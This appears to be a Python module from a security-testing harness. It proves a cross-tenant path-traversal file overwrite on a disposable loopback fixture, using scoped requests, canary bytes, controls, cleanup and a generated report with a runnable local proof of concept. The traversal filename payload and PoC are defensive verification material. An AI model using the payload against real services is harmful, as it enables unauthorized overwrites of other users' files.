"""Durable, local-only proof of the controlled tenant file overwrite.

Every HTTP attempt is reserved against a live PostgreSQL lease before dispatch.
Only the fixture's exact loopback routes and bounded canary bytes are accepted.
An uncertain persistent effect is left INCOMPLETE with its file lock held.
"""

from __future__ import annotations

import asyncio
from dataclasses import dataclass, field, replace
from hashlib import sha256
import json
import os
from pathlib import Path
import re
import secrets
from typing import Mapping
from urllib.parse import urlsplit
from uuid import uuid4

from .contracts import Candidate, CandidateStatus, EngagementPolicy, MissionTicket, TicketStatus
from .coordination import FailureDisposition, Lease, WorkerResult, WorkerVerdict
from .file_handling import FileWritePlan
from .file_target import start_file_test_server
from .http_executor import CapturedExchange, HttpExecutor
from .policy import PolicyBlocked, PolicyEnforcer
from .secure_artifacts import SecureArtifactStore
from .storage import PostgresStore, StaleLeaseError, StoredTicket, migrate


_VULNERABLE = "/api/files/upload/vulnerable"
_PROTECTED = "/api/files/upload"
_MARKER = "/api/files/marker.txt"
_RESET = "/__test__/reset-bob-marker"
_TRAVERSAL = "../tenant-b/marker.txt"
_WRONG = "../missing-tenant/marker.txt"


class FilePipelineUncertain(RuntimeError):
    """The local test did not meet an exact proof or cleanup precondition."""


@dataclass(frozen=True, slots=True)
class FilePipelineResult:
    hunter_ticket_id: str
    hunter_status: TicketStatus
    candidate_id: str | None
    candidate_status: CandidateStatus | None
    verifier_ticket_id: str | None
    verifier_status: TicketStatus | None
    verifier_run_id: str | None
    hunter_requests: int
    verifier_requests: int
    fresh_verifier_sessions: bool
    report_path: Path | None
    reason: str


@dataclass(frozen=True, slots=True)
class LocalFileDemoResult:
    schema: str
    engagement_id: str
    output_dir: Path
    artifact_key_path: Path
    pipeline: FilePipelineResult
    final_owner_marker: bytes = field(repr=False)
    expected_owner_marker: bytes = field(repr=False)


@dataclass(frozen=True, slots=True)
class FileEvidenceStep:
    name: str
    exchange: CapturedExchange = field(repr=False)
    digest: str


@dataclass(frozen=True, slots=True)
class _Phase:
    state: str
    reason: str
    steps: tuple[FileEvidenceStep, ...] = field(repr=False)
    request_count: int = 0
    session_digests: tuple[str, str] | None = None
    cleanup_confirmed: bool = False
    canary: bytes = field(default=b"", repr=False)

    def named(self) -> dict[str, FileEvidenceStep]:
        return {step.name: step for step in self.steps}

    def ids(self) -> tuple[str, ...]:
        return tuple(step.digest for step in self.steps)


def _validate_plan(plan: FileWritePlan) -> str:
    base = plan.base_url.rstrip("/")
    parsed = urlsplit(base)
    try:
        port = parsed.port
    except ValueError as exc:
        raise ValueError("durable file pipeline requires the loopback file fixture") from exc
    if (parsed.scheme != "http" or parsed.hostname != "127.0.0.1" or not port
            or parsed.username is not None or parsed.password is not None
            or parsed.path not in {"", "/"} or parsed.query or parsed.fragment):
        raise ValueError("durable file pipeline requires the loopback file fixture")
    if (plan.candidate_route not in {_VULNERABLE, _PROTECTED}
            or plan.protected_route != _PROTECTED
            or plan.traversal_filename != _TRAVERSAL or plan.wrong_filename != _WRONG):
        raise ValueError("durable file pipeline requires exact fixture routes and filenames")
    return base


def _routes(base: str) -> tuple[tuple[str, str], ...]:
    return tuple((method, base + path) for method, path in (
        ("POST", "/login"), ("GET", "/api/me"), ("GET", _MARKER),
        ("POST", _PROTECTED), ("POST", _VULNERABLE), ("POST", _RESET),
    ))


def _mission(policy: EngagementPolicy, plan: FileWritePlan, *, verifier: bool,
             hunter_ticket_id: str | None = None) -> MissionTicket:
    base = _validate_plan(plan)
    return MissionTicket(
        engagement_id=policy.engagement_id,
        target_url=base + plan.candidate_route,
        persona="alice",
        hypothesis=("Independently reproduce the controlled cross-tenant file write"
                    if verifier else "Filename normalization may cross Alice's tenant root"),
        permitted_tools=("http_executor",),
        permitted_actions=("authenticate", "read", "upload", "cleanup"),
        expected_evidence=("raw_http", "identity", "exact_bytes", "falsifying_controls", "cleanup"),
        success_criterion="Bob reads Alice's exact bounded canary; original marker is restored",
        stop_criterion="Any control, byte equality, budget, or cleanup disagreement",
        request_budget=17 if verifier else 15,
        request_allowlist=_routes(base),
        prerequisites=(hunter_ticket_id,) if verifier and hunter_ticket_id else (),
        resource_locks=(f"file-fixture:{base}", "account:alice", "account:bob",
                        "file:tenant-b:marker.txt"),
        priority=8 if verifier else 9,
        persistent_action=True,
    )


def build_file_hunter_mission(policy: EngagementPolicy, plan: FileWritePlan) -> MissionTicket:
    """Exact local canary mission with at most fifteen reserved HTTP attempts."""

    return _mission(policy, plan, verifier=False)


def build_file_verifier_mission(
    policy: EngagementPolicy, plan: FileWritePlan, hunter: MissionTicket,
) -> MissionTicket:
    """Distinct verifier mission dependent on the persisted hunter result."""

    expected = replace(build_file_hunter_mission(policy, plan),
                       ticket_id=hunter.ticket_id, idempotency_key=hunter.idempotency_key)
    if hunter != expected:
        raise ValueError("hunter mission differs from exact local file contract")
    return _mission(policy, plan, verifier=True, hunter_ticket_id=hunter.ticket_id)


def _json_object(exchange: CapturedExchange, label: str) -> dict[str, object]:
    try:
        value = json.loads(exchange.response_body)
    except (ValueError, UnicodeDecodeError) as exc:
        raise FilePipelineUncertain(f"{label} returned invalid JSON") from exc
    if not isinstance(value, dict):
        raise FilePipelineUncertain(f"{label} did not return a JSON object")
    return value


class _Runner:
    def __init__(self, store: PostgresStore, policy: EngagementPolicy, plan: FileWritePlan,
                 mission: MissionTicket, lease: Lease, artifacts: SecureArtifactStore) -> None:
        self.store, self.policy, self.plan = store, policy, plan
        self.mission, self.lease, self.artifacts = mission, lease, artifacts
        self.base = _validate_plan(plan)
        self.steps: list[FileEvidenceStep] = []
        self.request_count = 0
        self.mutation_attempted = False
        self.tokens: dict[str, str] = {}
        self.session_digests: dict[str, str] = {}
        self.owner_ticket = self._control_ticket(
            "bob", "Owner identity and marker read-back", ("authenticate", "read"),
            (("POST", self.base + "/login"), ("GET", self.base + "/api/me"),
             ("GET", self.base + _MARKER)),
        )
        self.unauth_ticket = self._control_ticket(
            "unauthenticated", "Unauthenticated upload denial", ("upload",),
            (("POST", self.base + plan.candidate_route),),
        )
        self.cleanup_ticket = self._control_ticket(
            "fixture-controller", "Restore controlled Bob marker", ("cleanup",),
            (("POST", self.base + _RESET),),
        )
        self.client = HttpExecutor(PolicyEnforcer(policy), timeout=5,
                                   reserve_request=self._reserve)

    def _control_ticket(self, persona: str, hypothesis: str,
                        actions: tuple[str, ...], routes: tuple[tuple[str, str], ...]) -> MissionTicket:
        return MissionTicket(
            engagement_id=self.mission.engagement_id,
            target_url=routes[0][1], persona=persona, hypothesis=hypothesis,
            permitted_tools=("http_executor",), permitted_actions=actions,
            expected_evidence=("raw_http",), success_criterion="Exact local control",
            stop_criterion="Any mismatch", request_budget=self.mission.request_budget,
            request_allowlist=routes,
            resource_locks=self.mission.resource_locks,
            persistent_action=persona in {"unauthenticated", "fixture-controller"},
        )

    def _reserve(self, ticket: MissionTicket, method: str, url: str, action: str) -> None:
        if (method, url) not in self.mission.request_allowlist or action not in self.mission.permitted_actions:
            raise PolicyBlocked("request absent from the durable file mission")
        path = url.removeprefix(self.base)
        if ticket == self.mission:
            allowed = (
                ticket.persona == "alice" and (
                    (method, path, action) in {
                        ("POST", "/login", "authenticate"),
                        ("GET", "/api/me", "read"),
                        ("GET", _MARKER, "read"),
                        ("POST", _PROTECTED, "upload"),
                        ("POST", _VULNERABLE, "upload"),
                    }
                )
            )
        elif ticket == self.owner_ticket:
            allowed = ticket.persona == "bob" and (method, path, action) in {
                ("POST", "/login", "authenticate"), ("GET", "/api/me", "read"),
                ("GET", _MARKER, "read"),
            }
        elif ticket == self.unauth_ticket:
            allowed = ticket.persona == "unauthenticated" and (method, path, action) == (
                "POST", self.plan.candidate_route, "upload",
            )
        elif ticket == self.cleanup_ticket:
            allowed = ticket.persona == "fixture-controller" and (method, path, action) == (
                "POST", _RESET, "cleanup",
            )
        else:
            allowed = False
        if not allowed:
            raise PolicyBlocked("file persona, action, or route is not admitted for this lease")
        try:
            owned = asyncio.run(self.store.heartbeat(self.lease, 30))
        except Exception as exc:
            raise StaleLeaseError("file worker could not confirm lease before dispatch") from exc
        if not owned:
            raise StaleLeaseError("file worker lost lease before dispatch")
        self.store.reserve_requests(self.lease, 1, str(uuid4()))
        self.request_count += 1
        if action in {"upload", "cleanup"}:
            self.mutation_attempted = True

    def send(self, name: str, ticket: MissionTicket, method: str, path: str,
             action: str, *, body: bytes = b"", headers: Mapping[str, str] | None = None) -> CapturedExchange:
        if any(step.name == name for step in self.steps):
            raise ValueError("duplicate file evidence role")
        exchange = self.client.request(
            ticket, method=method, url=self.base + path, action=action,
            headers=headers, body=body,
        )
        raw = exchange.artifact_bytes()
        digest = self.artifacts.put(raw)
        self.store.record_artifact(
            digest, len(raw), "application/json", str(self.artifacts.objects / digest),
            False, producer_lease=self.lease,
        )
        self.steps.append(FileEvidenceStep(name, exchange, digest))
        return exchange

    def login(self, persona: str) -> None:
        password = (self.plan.attacker_password if persona == "alice"
                    else self.plan.owner_password)
        ticket = self.mission if persona == "alice" else self.owner_ticket
        exchange = self.send(
            f"login_{persona}", ticket, "POST", "/login", "authenticate",
            body=json.dumps({"username": persona, "password": password}).encode(),
            headers={"Content-Type": "application/json"},
        )
        payload = _json_object(exchange, f"login_{persona}")
        tenant = "tenant-a" if persona == "alice" else "tenant-b"
        token = payload.get("access_token")
        if (exchange.status != 200 or payload.get("user") != persona
                or payload.get("tenant") != tenant or payload.get("token_type") != "Bearer"
                or not isinstance(token, str) or not token):
            raise FilePipelineUncertain(f"{persona} login identity disagreed")
        self.tokens[persona] = token
        self.session_digests[persona] = sha256(token.encode()).hexdigest()
        identity = self.send(
            f"identity_{persona}", ticket, "GET", "/api/me", "read",
            headers={"Authorization": f"Bearer {token}"},
        )
        if (identity.status != 200 or _json_object(identity, f"identity_{persona}") !=
                {"user": persona, "tenant": tenant}):
            raise FilePipelineUncertain(f"{persona} identity read-back disagreed")

    def read_marker(self, persona: str, name: str, expected: bytes) -> CapturedExchange:
        ticket = self.mission if persona == "alice" else self.owner_ticket
        exchange = self.send(
            name, ticket, "GET", _MARKER, "read",
            headers={"Authorization": f"Bearer {self.tokens[persona]}",
                     "X-Local-Readback-Phase": name},
        )
        tenant = "tenant-a" if persona == "alice" else "tenant-b"
        if (exchange.status != 200 or dict(exchange.response_headers).get("X-Owner-Tenant") != tenant
                or exchange.response_body != expected):
            raise FilePipelineUncertain(f"{name} exact marker bytes or owner identity disagreed")
        return exchange

    def upload(self, name: str, path: str, filename: str, content: bytes,
               *, unauthenticated: bool = False) -> CapturedExchange:
        ticket = self.unauth_ticket if unauthenticated else self.mission
        headers = {"Content-Type": "application/octet-stream", "X-Filename": filename}
        if not unauthenticated:
            headers["Authorization"] = f"Bearer {self.tokens['alice']}"
        return self.send(name, ticket, "POST", path, "upload", body=content, headers=headers)

    def cleanup(self) -> tuple[bool, str]:
        try:
            exchange = self.send(
                "cleanup", self.cleanup_ticket, "POST", _RESET, "cleanup",
                body=json.dumps({"tenant": "tenant-b", "filename": "marker.txt"}).encode(),
                headers={"Content-Type": "application/json",
                         "X-Local-Test-Control": self.plan.cleanup_token},
            )
            payload = _json_object(exchange, "cleanup")
            if (exchange.status != 200 or payload.get("tenant") != "tenant-b"
                    or payload.get("filename") != "marker.txt"
                    or payload.get("restored_sha256") != sha256(self.plan.expected_owner_marker).hexdigest()):
                return False, "fixture cleanup response did not confirm Bob's original marker"
            self.read_marker("bob", "cleanup_readback", self.plan.expected_owner_marker)
            return True, "Bob's original marker restored and read back"
        except Exception as exc:
            return False, f"fixture cleanup failed: {type(exc).__name__}: {exc}"

    def phase(self, state: str, reason: str, cleanup_confirmed: bool,
              canary: bytes) -> _Phase:
        digests = (self.session_digests["alice"], self.session_digests["bob"]) if (
            "alice" in self.session_digests and "bob" in self.session_digests
        ) else None
        return _Phase(state, reason, tuple(self.steps), self.request_count,
                      digests, cleanup_confirmed, canary)


def _check_upload(exchange: CapturedExchange, content: bytes) -> None:
    payload = _json_object(exchange, "candidate write")
    if (exchange.status != 201 or payload != {
        "stored_tenant": "tenant-b", "filename": "marker.txt",
        "length": len(content), "sha256": sha256(content).hexdigest(),
    }):
        raise FilePipelineUncertain("candidate response did not match Bob's exact canary write")


def _phase(runner: _Runner, *, verifier: bool,
           expected_verifier_canary: bytes | None = None) -> _Phase:
    plan = runner.plan
    canary = (f"audit-canary-verifier-{secrets.token_hex(16)}".encode()
              if verifier else plan.hunter_canary)
    control_canary = f"audit-canary-control-{secrets.token_hex(12)}".encode()
    state = "BLOCKED"
    reason = "file controls did not establish the claim"
    try:
        for persona in ("alice", "bob"):
            runner.login(persona)
        runner.read_marker("bob", "owner_before", plan.expected_owner_marker)
        runner.read_marker("alice", "attacker_before", plan.expected_attacker_marker)

        wrong = runner.upload("wrong_filename", _VULNERABLE,
                              plan.wrong_filename, control_canary)
        if wrong.status != 404 or _json_object(wrong, "wrong filename") != {
            "error": "storage path unavailable",
        }:
            raise FilePipelineUncertain("wrong filename control disagreed")
        runner.read_marker("bob", "owner_after_wrong", plan.expected_owner_marker)
        protected = runner.upload("protected_route", _PROTECTED,
                                  plan.traversal_filename, control_canary)
        if protected.status != 400 or _json_object(protected, "protected upload") != {
            "error": "filename leaves tenant storage root",
        }:
            raise FilePipelineUncertain("protected upload control disagreed")
        runner.read_marker("bob", "owner_after_protected", plan.expected_owner_marker)

        if verifier:
            unauth = runner.upload("unauthenticated", plan.candidate_route,
                                   plan.traversal_filename, control_canary,
                                   unauthenticated=True)
            if unauth.status != 401 or _json_object(unauth, "unauthenticated upload") != {
                "error": "authentication required",
            }:
                raise FilePipelineUncertain("unauthenticated control disagreed")
            runner.read_marker("bob", "owner_after_unauthenticated", plan.expected_owner_marker)

        write = runner.upload("candidate_write", plan.candidate_route,
                              plan.traversal_filename, canary)
        if plan.candidate_route == _PROTECTED:
            if write.status != 400 or _json_object(write, "protected candidate") != {
                "error": "filename leaves tenant storage root",
            }:
                raise FilePipelineUncertain("protected candidate did not deny traversal")
            runner.read_marker("bob", "owner_after_candidate", plan.expected_owner_marker)
            runner.read_marker("alice", "attacker_after_candidate", plan.expected_attacker_marker)
            state = "NEGATIVE"
            reason = "protected candidate denied traversal; exact owner marker did not change"
        else:
            _check_upload(write, canary)
            runner.read_marker("bob", "owner_after_candidate",
                               expected_verifier_canary if verifier and expected_verifier_canary is not None else canary)
            runner.read_marker("alice", "attacker_after_candidate", plan.expected_attacker_marker)
            state = "VERIFIED" if verifier else "CANDIDATE"
            reason = "exact cross-tenant canary bytes observed from Bob's authenticated marker read-back"
    except Exception as exc:
        reason = (str(exc) if isinstance(exc, (FilePipelineUncertain, PolicyBlocked, StaleLeaseError))
                  else f"{type(exc).__name__} during {'verifier' if verifier else 'hunter'} phase")
        state = "REJECTED" if verifier and isinstance(exc, FilePipelineUncertain) else "BLOCKED"
    cleaned = False
    if runner.mutation_attempted:
        cleaned, cleanup_reason = runner.cleanup()
        if not cleaned:
            state = "INCOMPLETE"
            reason = f"{reason}; {cleanup_reason}"
    if state in {"CANDIDATE", "VERIFIED", "NEGATIVE"} and not cleaned:
        state, reason = "INCOMPLETE", "file proof lacks authoritative cleanup read-back"
    return runner.phase(state, reason, cleaned, canary)


def _refs(phase: _Phase, *, verifier: bool) -> tuple[tuple[str, ...], tuple[str, ...], tuple[str, ...]]:
    steps = phase.named()
    def of(*names: str) -> tuple[str, ...]:
        return tuple(steps[name].digest for name in names if name in steps)
    baseline = of("login_alice", "identity_alice", "login_bob", "identity_bob",
                  "owner_before", "attacker_before")
    proof = of("candidate_write", "owner_after_candidate", "attacker_after_candidate",
               "cleanup", "cleanup_readback")
    controls = of("wrong_filename", "owner_after_wrong", "protected_route",
                  "owner_after_protected", *("unauthenticated", "owner_after_unauthenticated")
                  if verifier else ())
    return baseline, proof, controls


async def _incomplete(store: PostgresStore, lease: Lease, phase: _Phase,
                      reason: str) -> None:
    try:
        await store.record_result(lease, WorkerResult(
            lease.ticket.id, WorkerVerdict.INCOMPLETE, phase.ids(), detail=reason,
        ))
    except Exception:
        await store.record_failure(lease, FailureDisposition.INCOMPLETE, reason)


async def _phase_or_quarantine(store: PostgresStore, lease: Lease, runner: _Runner,
                               *, verifier: bool,
                               expected_verifier_canary: bytes | None = None) -> _Phase:
    try:
        return await asyncio.to_thread(
            _phase, runner, verifier=verifier,
            expected_verifier_canary=expected_verifier_canary,
        )
    except BaseException:
        await asyncio.shield(store.record_failure(
            lease, FailureDisposition.INCOMPLETE,
            "local file phase interrupted before authoritative read-back",
        ))
        raise


def render_persisted_file_report(
    store: PostgresStore, plan: FileWritePlan, candidate: Candidate,
    verifier: _Phase, run_id: str, verifier_ticket_id: str,
    artifacts: SecureArtifactStore,
) -> str:
    """Render only an independently verified, readable, exact-byte local proof."""

    baseline, proof, controls = _refs(verifier, verifier=True)
    store.require_verified_run(
        candidate.candidate_id, run_id, verifier_ticket_id,
        baseline_artifacts=baseline, proof_artifacts=proof,
        control_artifacts=controls,
    )
    if verifier.state != "VERIFIED" or not verifier.cleanup_confirmed:
        raise ValueError("file report requires independent proof and cleanup")
    steps = verifier.named()
    expected_status = {
        "login_alice": 200, "identity_alice": 200, "login_bob": 200, "identity_bob": 200,
        "owner_before": 200, "attacker_before": 200, "wrong_filename": 404,
        "owner_after_wrong": 200, "protected_route": 400,
        "owner_after_protected": 200, "unauthenticated": 401,
        "owner_after_unauthenticated": 200, "candidate_write": 201,
        "owner_after_candidate": 200, "attacker_after_candidate": 200,
        "cleanup": 200, "cleanup_readback": 200,
    }
    if not set(expected_status).issubset(steps) or any(
        steps[name].exchange.status != status for name, status in expected_status.items()
    ):
        raise ValueError("file report status controls disagree")
    for step in steps.values():
        if (sha256(step.exchange.artifact_bytes()).hexdigest() != step.digest
                or artifacts.get(step.digest) != step.exchange.artifact_bytes()):
            raise ValueError("file report artifact bytes disagree with encrypted evidence")
    for name in ("owner_before", "owner_after_wrong", "owner_after_protected",
                 "owner_after_unauthenticated", "cleanup_readback"):
        if steps[name].exchange.response_body != plan.expected_owner_marker:
            raise ValueError("file report owner baseline or cleanup bytes disagree")
    if (steps["attacker_before"].exchange.response_body != plan.expected_attacker_marker
            or steps["attacker_after_candidate"].exchange.response_body != plan.expected_attacker_marker
            or steps["owner_after_candidate"].exchange.response_body != verifier.canary):
        raise ValueError("file report exact cross-tenant effect disagrees")
    _check_upload(steps["candidate_write"].exchange, verifier.canary)
    if _json_object(steps["identity_alice"].exchange, "alice identity") != {
        "user": "alice", "tenant": "tenant-a",
    } or _json_object(steps["identity_bob"].exchange, "bob identity") != {
        "user": "bob", "tenant": "tenant-b",
    }:
        raise ValueError("file report identities disagree")

    def evidence(name: str) -> str:
        step = steps[name]
        return (f"- `{name}`: `{step.exchange.method} {step.exchange.url}` → "
                f"`{step.exchange.status}`; SHA-256 `{step.digest}`")

    return "\n".join((
        "# Controlled cross-tenant file overwrite on isolated local target", "",
        "## Summary", "",
        "Alice's authenticated upload can overwrite Bob's tenant marker by supplying a traversal filename. A fresh verifier read back the exact canary bytes as Bob.",
        "", "## Impact", "",
        "This proves an unauthorized cross-tenant file write in the disposable fixture. It does not establish code execution or an effect on an external service.",
        "", "## Steps to reproduce", "",
        "1. Sign in as Alice and Bob; confirm their distinct tenant identities and original marker bytes.",
        f"2. Upload a bounded canary as Alice to `{_VULNERABLE}` with `X-Filename: {_WRONG}`; confirm HTTP 404 and Bob's unchanged marker.",
        f"3. Upload to `{_PROTECTED}` with `X-Filename: {_TRAVERSAL}`; confirm HTTP 400 and Bob's unchanged marker.",
        f"4. Upload to `{_VULNERABLE}` with the same traversal filename; confirm HTTP 201 and Bob's exact canary bytes on a separate authenticated read.",
        "5. Confirm Alice's own marker did not change. Restore Bob's original marker and read it back.",
        "", "## Proof", "",
        f"Fresh verifier canary SHA-256: `{sha256(verifier.canary).hexdigest()}`. Bob's authenticated before/after/cleanup reads matched exact bytes.",
        *(evidence(name) for name in expected_status),
        "", "## Runnable local PoC", "",
        "Run from the repository root. This starts a new disposable loopback fixture and obtains its generated test credentials.",
        "", *_local_poc_lines(),
        "", "## Remediation", "",
        "Reject filenames with path separators or dot segments before joining them to a tenant root, and verify the resolved destination remains inside the authenticated tenant's storage root.",
        "",
    ))


def _local_poc_lines() -> tuple[str, ...]:
    return (
        "```bash", "PYTHONPATH=src python3 - <<'PY'",
        "import json", "from urllib.error import HTTPError",
        "from urllib.request import Request, ProxyHandler, build_opener",
        "from swarm_harness.file_target import start_file_test_server",
        "opener = build_opener(ProxyHandler({}))",
        "with start_file_test_server() as target:",
        "    base = target.base_url", "    state = target.state",
        "    def send(method, path, body=b'', headers=None):",
        "        request = Request(base + path, data=body if method == 'POST' else None, headers=headers or {}, method=method)",
        "        try:",
        "            with opener.open(request, timeout=5) as response: return response.status, response.read()",
        "        except HTTPError as error: return error.code, error.read()",
        "    def login(user, password):",
        "        status, raw = send('POST', '/login', json.dumps({'username':user,'password':password}).encode(), {'Content-Type':'application/json'})",
        "        payload = json.loads(raw)",
        "        assert status == 200 and payload['user'] == user",
        "        return payload['access_token']",
        "    alice = login('alice', target.credentials.alice_password)",
        "    bob = login('bob', target.credentials.bob_password)",
        "    a = {'Authorization':'Bearer ' + alice}",
        "    b = {'Authorization':'Bearer ' + bob}",
        "    def marker(headers): return send('GET', '/api/files/marker.txt', headers=headers)",
        "    before_status, before = marker(b)",
        "    assert before_status == 200 and before == state.bob_marker",
        "    canary = b'audit-canary-local-replay'",
        "    try:",
        "        def upload(path, filename, token=True):",
        "            h = {'Content-Type':'application/octet-stream', 'X-Filename':filename}",
        "            if token: h.update(a)",
        "            return send('POST', path, canary, h)",
        "        wrong_status, _ = upload('/api/files/upload/vulnerable', '../missing-tenant/marker.txt')",
        "        assert wrong_status == 404 and marker(b) == (200, before)",
        "        protected_status, _ = upload('/api/files/upload', '../tenant-b/marker.txt')",
        "        assert protected_status == 400 and marker(b) == (200, before)",
        "        unauth_status, _ = upload('/api/files/upload/vulnerable', '../tenant-b/marker.txt', False)",
        "        assert unauth_status == 401 and marker(b) == (200, before)",
        "        write_status, write_raw = upload('/api/files/upload/vulnerable', '../tenant-b/marker.txt')",
        "        assert write_status == 201 and json.loads(write_raw)['stored_tenant'] == 'tenant-b'",
        "        assert marker(b) == (200, canary) and marker(a) == (200, state.alice_marker)",
        "        print(json.dumps({'wrong_filename':wrong_status, 'protected':protected_status, 'unauthenticated':unauth_status, 'owner_before':before.decode(), 'owner_after':canary.decode()}))",
        "    finally:",
        "        status, raw = send('POST', '/__test__/reset-bob-marker', json.dumps({'tenant':'tenant-b','filename':'marker.txt'}).encode(), {'Content-Type':'application/json','X-Local-Test-Control':state.cleanup_token})",
        "        assert status == 200 and json.loads(raw)['restored_sha256']",
        "        assert marker(b) == (200, before)",
        "PY", "```",
    )


async def run_local_file_pipeline(
    store: PostgresStore, policy: EngagementPolicy, plan: FileWritePlan,
    artifacts: SecureArtifactStore, *, hunter_mission: MissionTicket | None = None,
    hunter_worker: str = "local-file-hunter",
    verifier_worker: str = "independent-file-verifier",
    lease_seconds: float = 90.0,
    expected_verifier_canary: bytes | None = None,
    report_path: str | Path | None = None,
) -> FilePipelineResult:
    """Run one controlled file test; never auto-replay a persistent ticket."""

    if not hunter_worker or not verifier_worker or hunter_worker == verifier_worker:
        raise ValueError("hunter and verifier workers must have distinct identities")
    if store.engagement_id != policy.engagement_id or lease_seconds <= 0:
        raise ValueError("store, engagement or lease duration disagreed")
    if not isinstance(artifacts, SecureArtifactStore) or store.artifact_reader is None:
        raise ValueError("encrypted artifacts and an authenticated PostgreSQL artifact reader are required")
    base = _validate_plan(plan)
    if (policy.allowed_origins != (base,) or policy.allowed_ip_networks != ("127.0.0.1/32",)
            or not {"alice", "bob", "unauthenticated", "fixture-controller"}.issubset(policy.allowed_personas)
            or not {"authenticate", "read", "upload", "cleanup"}.issubset(policy.allowed_actions)
            or not policy.allow_mutations):
        raise ValueError("durable file pipeline requires exact loopback mutation scope")
    hunter = hunter_mission or build_file_hunter_mission(policy, plan)
    expected = replace(build_file_hunter_mission(policy, plan),
                       ticket_id=hunter.ticket_id, idempotency_key=hunter.idempotency_key)
    if hunter != expected:
        raise ValueError("hunter mission differs from exact local file contract")
    store.admit_engagement(policy)
    store.admit_ticket(StoredTicket.from_mission(
        hunter, timeout_seconds=lease_seconds, max_attempts=1, replay_safe=False,
    ))
    hunter_lease = await store.try_lease(hunter.ticket_id, hunter_worker, lease_seconds)
    if hunter_lease is None:
        raise FilePipelineUncertain("hunter mission could not acquire its durable lease")
    hunt = await _phase_or_quarantine(
        store, hunter_lease, _Runner(store, policy, plan, hunter, hunter_lease, artifacts),
        verifier=False,
    )
    if hunt.state == "INCOMPLETE":
        await _incomplete(store, hunter_lease, hunt, hunt.reason)
        return FilePipelineResult(
            hunter.ticket_id, store.ticket_status(hunter.ticket_id), None, None,
            None, None, None, hunt.request_count, 0, False, None, hunt.reason,
        )
    if hunt.state == "NEGATIVE":
        verdict = WorkerVerdict.TESTED_NEGATIVE
    elif hunt.state == "CANDIDATE":
        verdict = WorkerVerdict.CANDIDATE
    else:
        verdict = WorkerVerdict.BLOCKED
    baseline, proof, controls = _refs(hunt, verifier=False)
    candidate = (Candidate(
        engagement_id=policy.engagement_id, ticket_id=hunter.ticket_id,
        protected_effect="Alice overwrote Bob's controlled tenant marker with exact canary bytes",
        baseline_artifacts=baseline, proof_artifacts=proof,
        control_artifacts=controls, owner_persona="bob", attacker_persona="alice",
    ) if verdict is WorkerVerdict.CANDIDATE else None)
    try:
        if verdict is WorkerVerdict.TESTED_NEGATIVE:
            store.record_negative_proof(
                hunter_lease, baseline_artifacts=baseline,
                tested_artifacts=proof, control_artifacts=controls,
            )
        await store.record_result(hunter_lease, WorkerResult(
            hunter.ticket_id, verdict, hunt.ids(), detail=hunt.reason, candidate=candidate,
        ))
    except BaseException:
        await asyncio.shield(store.record_failure(
            hunter_lease, FailureDisposition.INCOMPLETE, "file hunter result commit interrupted",
        ))
        raise
    if candidate is None:
        return FilePipelineResult(
            hunter.ticket_id, store.ticket_status(hunter.ticket_id), None, None,
            None, None, None, hunt.request_count, 0, False, None, hunt.reason,
        )
    if store.submit_candidate(candidate, hunter_worker) is not CandidateStatus.NEEDS_VERIFICATION:
        raise FilePipelineUncertain("hunter candidate did not enter independent verification state")

    verifier = build_file_verifier_mission(policy, plan, hunter)
    store.admit_verifier_ticket(
        candidate.candidate_id,
        StoredTicket.from_mission(verifier, timeout_seconds=lease_seconds,
                                  max_attempts=1, replay_safe=False),
        verifier_worker,
    )
    verifier_lease = await store.try_lease(verifier.ticket_id, verifier_worker, lease_seconds)
    if verifier_lease is None:
        raise FilePipelineUncertain("verifier mission could not acquire its durable lease")
    checked = await _phase_or_quarantine(
        store, verifier_lease,
        _Runner(store, policy, plan, verifier, verifier_lease, artifacts),
        verifier=True, expected_verifier_canary=expected_verifier_canary,
    )
    fresh = bool(checked.session_digests and hunt.session_digests
                 and all(left != right for left, right in zip(
                     checked.session_digests, hunt.session_digests)))
    if checked.state == "INCOMPLETE" or (checked.state == "VERIFIED" and not fresh):
        reason = checked.reason if checked.state == "INCOMPLETE" else "verifier reused hunter sessions"
        await _incomplete(store, verifier_lease, checked, reason)
        return FilePipelineResult(
            hunter.ticket_id, store.ticket_status(hunter.ticket_id),
            candidate.candidate_id, store.candidate_status(candidate.candidate_id),
            verifier.ticket_id, store.ticket_status(verifier.ticket_id), None,
            hunt.request_count, checked.request_count, fresh, None, reason,
        )
    outcome = (CandidateStatus.VERIFIED if checked.state == "VERIFIED"
               else CandidateStatus.REJECTED if checked.state in {"REJECTED", "NEGATIVE"}
               else CandidateStatus.BLOCKED)
    baseline, proof, controls = _refs(checked, verifier=True)
    try:
        run_id = await asyncio.to_thread(
            store.record_verification,
            candidate.candidate_id, verifier_worker, outcome,
            baseline_artifacts=baseline, proof_artifacts=proof,
            control_artifacts=controls, detail=checked.reason,
            verifier_lease=verifier_lease,
        )
    except BaseException:
        await asyncio.shield(store.record_failure(
            verifier_lease, FailureDisposition.INCOMPLETE, "file verifier proof commit interrupted",
        ))
        raise
    output: Path | None = None
    if outcome is CandidateStatus.VERIFIED and report_path is not None:
        for digest in set(candidate.baseline_artifacts + candidate.proof_artifacts
                          + candidate.control_artifacts + baseline + proof + controls):
            artifacts.label(digest, reference_ids=(f"report:{candidate.candidate_id}",))
        report = render_persisted_file_report(
            store, plan, candidate, checked, run_id, verifier.ticket_id, artifacts,
        )
        output = Path(report_path)
        _write_private(output, report.encode())
    return FilePipelineResult(
        hunter.ticket_id, store.ticket_status(hunter.ticket_id),
        candidate.candidate_id, store.candidate_status(candidate.candidate_id),
        verifier.ticket_id, store.ticket_status(verifier.ticket_id), run_id,
        hunt.request_count, checked.request_count, fresh, output, checked.reason,
    )


def _write_private(path: Path, data: bytes) -> None:
    flags = os.O_WRONLY | os.O_CREAT | os.O_EXCL
    if hasattr(os, "O_NOFOLLOW"):
        flags |= os.O_NOFOLLOW
    fd = os.open(path, flags, 0o600)
    with os.fdopen(fd, "wb") as handle:
        os.fchmod(handle.fileno(), 0o600)
        handle.write(data)
        handle.flush()
        os.fsync(handle.fileno())


def run_local_file_demo(
    dsn: str, output_dir: str | Path, *, schema: str | None = None,
    candidate_route: str = _VULNERABLE,
    invalid_cleanup_token: bool = False,
    expected_verifier_canary: bytes | None = None,
) -> LocalFileDemoResult:
    """Start a disposable target/schema and write a verified local report."""

    schema = schema or f"file_{uuid4().hex}"
    if re.fullmatch(r"[a-z][a-z0-9_]{0,62}", schema) is None:
        raise ValueError("schema must be a simple lowercase PostgreSQL identifier")
    output = Path(output_dir).expanduser().absolute()
    if output.is_symlink():
        raise ValueError("output directory cannot be a symlink")
    output.mkdir(parents=True, exist_ok=True, mode=0o700)
